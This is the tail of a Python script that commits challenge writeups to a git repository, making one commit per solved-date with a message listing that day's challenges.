            msg = f"docs(th-writeups): add scaffold and challenges solved on {date}"
        else:
            msg = f"docs(th-writeups): add challenges solved on {date}"
        detail = "\n".join(f"- {n}" for n in names)
        full_msg = f"{msg}\n\n{detail}\n"
        subprocess.run(["git", "-C", REPO, "commit", "-q", "-m", full_msg], check=True, env=env)

if __name__ == "__main__":
    written_by_date = build()
    commit_per_day(written_by_date)
    print("done")
